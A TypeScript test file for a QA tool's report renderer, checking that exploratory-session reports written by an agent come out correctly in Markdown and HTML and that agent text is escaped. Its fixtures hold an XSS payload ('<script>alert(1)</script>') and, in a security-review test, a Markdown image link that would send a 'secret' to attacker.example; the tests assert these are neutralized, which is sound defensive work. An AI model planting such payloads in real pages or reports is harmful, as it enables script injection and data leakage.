import type { EvidenceEntry, ExploreSession } from "@qajitsu/core";
import { ExploreSessionSchema } from "@qajitsu/core";
import { describe, expect, it } from "vitest";
import { renderExploreHtml, renderExploreMarkdown } from "./explore.js";

const session: ExploreSession = ExploreSessionSchema.parse({
  schema: 1,
  id: "S01",
  ticket: "DEMO-4",
  run: "20261005-1000-aaaa",
  goal: "Check checkout around the terms change",
  environment: { name: "local", baseUrl: "http://127.0.0.1:3000" },
  model: "local/gemma",
  startedAt: "2026-10-05T10:00:00Z",
  endedAt: "2026-10-05T10:04:00Z",
  endReason: "step-budget",
  budget: { minutes: 10, steps: 3 },
  summary: "Checkout stays disabled.",
  actions: [
    {
      id: "A01",
      action: "goto",
      target: "/app/checkout",
      ok: true,
      url: "http://127.0.0.1:3000/app/checkout",
      screenshot: "A01.png",
      at: "t1",
    },
    {
      id: "A02",
      action: "click",
      target: "testid:terms",
      ok: true,
      url: "http://127.0.0.1:3000/app/checkout",
      screenshot: "A02.png",
      at: "t2",
    },
    {
      id: "A03",
      action: "click",
      target: "testid:place-order",
      ok: false,
      error: "element is disabled",
      url: "http://127.0.0.1:3000/app/checkout",
      screenshot: "A03.png",
      at: "t3",
    },
  ],
  observations: [
    {
      id: "O1",
      title: "Place order stays disabled <script>alert(1)</script>",
      kind: "possible-bug",
      severity: "high",
      description: "After accepting the terms the button is still disabled.",
      steps: ["A01", "A02", "A03"],
      expected: "Button enabled",
      actual: "Button disabled",
    },
  ],
  recordings: ["recordings/video.webm", "recordings/network.har"],
});
const manifest: EvidenceEntry[] = [
  "A01.png",
  "A02.png",
  "A03.png",
  "recordings/video.webm",
  "recordings/network.har",
].map((path, i) => ({ path, caseId: "explore", kind: "screenshot", sha256: String(i).repeat(64), bytes: 1 }));

describe("exploratory session report (REQ-EXEC-15/AC6)", () => {
  it("REQ-EXEC-15/AC6 + REQ-EXEC-15/AC3: Markdown lists the goal, why it ended, observations with steps, screenshots by hash and no statuses", () => {
    const md = renderExploreMarkdown(session, manifest);
    expect(md).toContain("# Exploratory session S01 for DEMO-4");
    expect(md).toContain("ended because the step budget was used (enforced by QAJitsu)");
    expect(md).toContain("### O1 · Place order stays disabled");
    expect(md).toContain(
      "3. A03 click testid:place-order → http://127.0.0.1:3000/app/checkout · [A03.png](evidence/A03.png) `222222222222`",
    );
    expect(md).toContain("| A03 | click testid:place-order | error: element is disabled |");
    expect(md).toContain("[recordings/video.webm](evidence/recordings/video.webm)");
    expect(md).not.toMatch(/\b(PASSED|FAILED|BLOCKED|NEEDS_REVIEW)\b/);
  });

  it("REQ-EXEC-15/AC6: the HTML page shows step screenshots, the timeline and the video; agent text is escaped", () => {
    const html = renderExploreHtml(session, manifest);
    expect(html).toContain('<img src="evidence/A02.png" alt="A02 after the action"');
    expect(html).toContain('<video src="evidence/recordings/video.webm" controls');
    expect(html).toContain('<tr id="A03" class="bad">');
    expect(html).toContain(
      "qajitsu explore promote DEMO-4 --run 20261005-1000-aaaa --session S01 --observation O1",
    );
    expect(html).not.toContain("<script>");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toMatch(/\b(PASSED|FAILED|BLOCKED|NEEDS_REVIEW)\b/);
  });

  it("REQ-EXEC-70/AC1+AC5: a mobile session names its app and device, plays its recording and shows what code noted on an action", () => {
    const mobile = ExploreSessionSchema.parse({
      ...session,
      mobile: {
        platform: "android",
        device: "pixel-8",
        app: "dev.shop",
        version: "1.4.2",
        sha256: "a".repeat(64),
      },
      actions: session.actions.map((a, i) => (i === 0 ? { ...a, note: "left the app | <b>back</b>" } : a)),
      recordings: ["recordings/screen.mp4"],
    });
    const html = renderExploreHtml(mobile, []);
    expect(html).toContain("app dev.shop 1.4.2 on pixel-8 (Android), sha256 aaaaaaaaaaaa");
    expect(html).toContain('<video src="evidence/recordings/screen.mp4" controls');
    expect(html).toContain("<br><b>left the app | &lt;b&gt;back&lt;/b&gt;</b>");
    const md = renderExploreMarkdown(mobile, []);
    expect(md).toContain("on pixel-8 (Android)");
    expect(md).toContain("(left the app \\| <b>back</b>)");
    expect(renderExploreHtml(session, [])).not.toContain("on pixel-8");
  });

  it("REQ-EXEC-25/AC5: the checklist, findings and comment come in that order; not done is shown, agent text escaped", () => {
    const withClaims = ExploreSessionSchema.parse({
      ...session,
      checklist: [
        { item: "open checkout", source: "explorer", actions: ["A01"] },
        { item: "<b>pay</b>", source: "explorer", actions: [], notDone: "no test card" },
      ],
      findings: [{ text: "Place order stays disabled", actions: ["A01"] }],
    });
    const md = renderExploreMarkdown(withClaims, []);
    expect(md).toContain("Items written by the explorer from the goal: compare it with the goal.");
    expect(md).toContain("| 1 | open checkout | A01 goto /app/checkout |");
    expect(md).toContain("| 2 | \\<b\\>pay\\</b\\> | **not done**: no test card |");
    expect(md).toContain("- Place order stays disabled (A01 goto /app/checkout)");
    expect(md.indexOf("## Findings")).toBeLessThan(md.indexOf("## Explorer's comment"));
    const html = renderExploreHtml(withClaims, []);
    expect(html).toContain("&lt;b&gt;pay&lt;/b&gt;");
    expect(html).not.toContain("<b>pay</b>");
    expect(html).toContain('<tr class="bad"><td>2</td>');
  });

  it("security review L6: agent text in report.md cannot load an image or make a link", () => {
    const md = renderExploreMarkdown(
      ExploreSessionSchema.parse({
        ...session,
        summary: "see ![x](https://attacker.example/?q=secret) and <img src=x>",
        findings: [{ text: "[click](https://attacker.example)", actions: ["A01"] }],
      }),
      [],
    );
    expect(md).not.toContain("![x](");
    expect(md).not.toMatch(/(^|[^\\])<img/);
    expect(md).not.toMatch(/[^\\]\[click\]/);
  });
});
